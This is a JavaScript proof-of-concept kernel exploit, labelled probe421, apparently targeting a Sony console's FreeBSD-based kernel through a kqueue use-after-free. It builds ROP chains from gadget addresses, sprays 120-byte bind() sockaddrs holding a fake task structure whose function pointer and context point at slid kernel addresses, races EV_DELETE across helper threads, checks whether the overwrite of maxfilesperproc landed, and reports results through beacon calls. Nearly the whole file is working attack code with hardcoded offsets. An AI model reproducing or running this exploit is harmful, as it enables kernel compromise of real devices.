// probe421 — deeper backlog, shorter bounded spray — bounded 400-bind self-draining spray — self-draining 120-byte bind spray after EV_DELETE.
//
// The audit proved free() goes to a Sony 125-deep quarantine cache[0], while
// malloc pops the separate stock cache[1]; one free is invisible to the next
// alloc. A uniform bind(namelen=120) spray both allocates from and refills the
// quarantine, so the victim hook is overwritten regardless of order. Every
// allocation carries the fake task:
//   +0x48 ta_link.next = 0, +0x50 ta_pending = 128,
//   +0x58 ta_func = 0x80472868+slide, +0x60 ta_context = maxfilesperproc+slide
//
// R0 kqDecoy, kqVictim, bind socket, gate socketpair
// R1 8 ticklers; spray helper gated; decoys; sleep; victim; sleep; EV_DELETE;
//    release spray; (helper loops bind)
// R2 poll(129) -> EINVAL if write landed
const SYS = { kqueue: 362, kevent: 363, close: 6, socket: 97, socketpair: 135, bind: 104, recvfrom: 29, sendto: 133, nanosleep: 240, poll: 209 };
const KD = 600, NTICK = 8, NB = 280, SA_LEN = 120;
const P421_THUNK0 = 0xffffffff80472868n, P421_MAXF0 = 0xffffffff83b60428n;
const P421_SLIDE = 0x5e220000n;
const P421_BIG = 129;
let decCh = 0, vicCh = 0, delCh = 0, tsPast = 0, sa = 0, sleep50 = 0, sleepV = 0, pbig = 0;
let wakebuf = 0, gatefds = 0, buf8 = 0, parkTs = 0;
let kqDecoy = -1, kqVictim = -1, bsock = -1, gateRd = -1, gateWr = -1;
let armDec = -2, armVic = -2, evDel = -2, wake = -2, post129 = -2, post129e = -1, late129 = -2;
const tick = [];
const sprayParam = { p: 0 };
function setTs(addr, sec, frac) { write64(addr, BigInt(sec)); write64(addr + 8, frac); }
function fillPast(base, count, ident0, tsAddr) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsAddr);
    write64(b + 0x18, 0n);
  }
}
function buildSa() {
  const thunk = P421_THUNK0 + P421_SLIDE;
  const target = P421_MAXF0 + P421_SLIDE;
  for (let i = 0; i < SA_LEN; i++) write8(sa + i, 0);
  write8(sa + 0, 16); write8(sa + 1, 2);
  write8(sa + 2, 0); write8(sa + 3, 80);
  write8(sa + 4, 192); write8(sa + 5, 0); write8(sa + 6, 2); write8(sa + 7, 1);
  write32(sa + 0x48, 0);
  write32(sa + 0x50, 128);
  write64(sa + 0x58, thunk);
  write64(sa + 0x60, target);
}
function buildBig() {
  for (let i = 0; i < P421_BIG; i++) {
    write32(pbig + i * 8, 0xffffffff);
    write32(pbig + i * 8 + 4, 0);
  }
}
function makeThread(t, stSize, body) {
  const st = malloc(stSize);
  const param = malloc(0x68);
  const tl = malloc(0x40); const ct = malloc(8); const pt = malloc(8);
  const hH = st + 0x400;
  const hb = [];
  hb.push(t.pop_rax); hb.push(t.ret);
  body(hb, hH);
  for (let i = 0; i < hb.length; i++) write64(hH + i * 8, hb[i]);
  write64(param + 0x00, t.pop_rax);
  write64(param + 0x10, st);
  write64(param + 0x18, 0x400);
  write64(param + 0x20, tl);
  write64(param + 0x30, ct);
  write64(param + 0x38, pt);
  return param;
}
function gateRead(t, hb) {
  hb.push(t.pop_rax); hb.push(SYS.recvfrom);
  hb.push(t.pop_rdi); hb.push(gateRd);
  hb.push(t.pop_rsi); hb.push(buf8);
  hb.push(t.pop_rdx); hb.push(1);
  hb.push(t.pop_rcx); hb.push(0);
  hb.push(t.pop_r8); hb.push(0);
  hb.push(t.pop_r9); hb.push(0);
  hb.push(t.syscall_wrapper);
}
function poc_prepare() {
  decCh = malloc(KD * 0x20);
  vicCh = malloc(0x20);
  delCh = malloc(0x20);
  tsPast = malloc(16);
  sa = malloc(SA_LEN);
  sleep50 = malloc(16); sleepV = malloc(16);
  pbig = malloc(P421_BIG * 8);
  wakebuf = malloc(16); gatefds = malloc(8); buf8 = malloc(8); parkTs = malloc(16);
  setTs(tsPast, -1, 0n);
  write64(sleep50, 0n); write64(sleep50 + 8, 50000n);
  write64(sleepV, 0n); write64(sleepV + 8, 200000n);
  fillPast(decCh, KD, 0x1000, tsPast);
  fillPast(vicCh, 1, 0x7000, tsPast);
  for (let i = 0; i < 0x20; i++) write8(delCh + i, 0);
  write64(delCh + 0, 0x7000n);
  write32(delCh + 8, 0x0002fff1);
  for (let i = 0; i < 16; i++) write8(wakebuf + i, 0x41);
  write64(parkTs, 100n); write64(parkTs + 8, 0n);
  buildSa();
  globalThis.POC_ROUNDS = 4;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqDecoy' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqVictim' },
    { rax: SYS.socket, address: t.syscall_wrapper, args: [2, 2, 0], tag: 'bsock' },
    { rax: SYS.socketpair, address: t.syscall_wrapper, args: [1, 1, 0, gatefds], tag: 'gate' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    buildSa();
    const lk = Number(t.errno_fn) - OFFSETS.lk_errno;
    const thrNew = lk + 0x1d470;
    if (tick.length === 0) {
      for (let k = 0; k < NTICK; k++) {
        tick.push(makeThread(t, 0x800, (hb, hH) => {
          const ev = malloc(0x20);
          const loop = hb.length;
          hb.push(t.pop_rax); hb.push(SYS.kevent);
          hb.push(t.pop_rdi); hb.push(kqDecoy);
          hb.push(t.pop_rsi); hb.push(0);
          hb.push(t.pop_rdx); hb.push(0);
          hb.push(t.pop_rcx); hb.push(ev);
          hb.push(t.pop_r8); hb.push(1);
          hb.push(t.pop_r9); hb.push(0);
          hb.push(t.syscall_wrapper);
          hb.push(t.pop_rsp); hb.push(hH + loop * 8);
        }));
      }
      sprayParam.p = makeThread(t, 0x5800, (hb, hH) => {
        gateRead(t, hb);
        for (let k = 0; k < NB; k++) {
          hb.push(t.pop_rax); hb.push(SYS.bind);
          hb.push(t.pop_rdi); hb.push(bsock);
          hb.push(t.pop_rsi); hb.push(sa);
          hb.push(t.pop_rdx); hb.push(SA_LEN);
          hb.push(t.syscall_wrapper);
        }
        const park = hb.length;
        hb.push(t.pop_rax); hb.push(SYS.nanosleep);
        hb.push(t.pop_rdi); hb.push(parkTs);
        hb.push(t.pop_rsi); hb.push(0);
        hb.push(t.syscall_wrapper);
        hb.push(t.pop_rsp); hb.push(hH + park * 8);
      });
    }
    const plan = [];
    for (let k = 0; k < NTICK; k++) plan.push({ address: thrNew, args: [tick[k], 0x68], tag: 'tick' + k });
    plan.push({ address: thrNew, args: [sprayParam.p, 0x68], tag: 'spray' });
    plan.push({ rax: SYS.kevent, address: t.syscall_wrapper, args: [kqDecoy, decCh, KD, 0, 0, 0], tag: 'armDec' });
    plan.push({ rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep50, 0], tag: 'sleep50' });
    plan.push({ rax: SYS.kevent, address: t.syscall_wrapper, args: [kqVictim, vicCh, 1, 0, 0, 0], tag: 'armVic' });
    plan.push({ rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleepV, 0], tag: 'sleepV' });
    plan.push({ rax: SYS.kevent, address: t.syscall_wrapper, args: [kqVictim, delCh, 1, 0, 0, 0], tag: 'evDel' });
    plan.push({ rax: SYS.sendto, address: t.syscall_wrapper, args: [gateWr, wakebuf, 1, 0, 0, 0], tag: 'wake' });
    plan.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return plan;
  }
  if (R === 2) {
    buildBig();
    return [{ rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P421_BIG, 0], tag: 'post129' },
            { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  buildBig();
  return [{ rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P421_BIG, 0], tag: 'late129' },
          { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => { try { return read_uint32(read_memory(Number(BigInt.asUintN(64, p)), 4, 'e'), 0); } catch (x) { return -1; } };
  if (R === 0) {
    kqDecoy = num(v[1]); kqVictim = num(v[2]); bsock = num(v[3]);
    try { gateRd = read_uint32(read_memory(gatefds, 4, 's'), 0); gateWr = read_uint32(read_memory(gatefds + 4, 4, 's'), 0); } catch (x) {}
    return false;
  }
  if (R === 1) {
    armDec = num(v[NTICK + 2]); armVic = num(v[NTICK + 4]); evDel = num(v[NTICK + 6]); wake = num(v[NTICK + 7]);
    beacon('P421B', `armDec=${armDec}|armVic=${armVic}|evDel=${evDel}|wake=${wake}|bsock=${bsock}|gate=${gateRd},${gateWr}`);
    return false;
  }
  if (R === 2) {
    post129 = num(v[1]);
    const ep = v[2]; if (ep !== null && ep !== undefined) post129e = errnoAt(ep);
    beacon('P421P', `post129=${post129}/${post129e}`);
    return false;
  }
  late129 = num(v[1]);
  beacon('P421LATE', `late129=${late129}`);
  return false;
}
function poc_finish() {
  beacon('P421', `armDec=${armDec}|armVic=${armVic}|evDel=${evDel}|wake=${wake}|post129=${post129}/${post129e}|late=${late129}`);
}
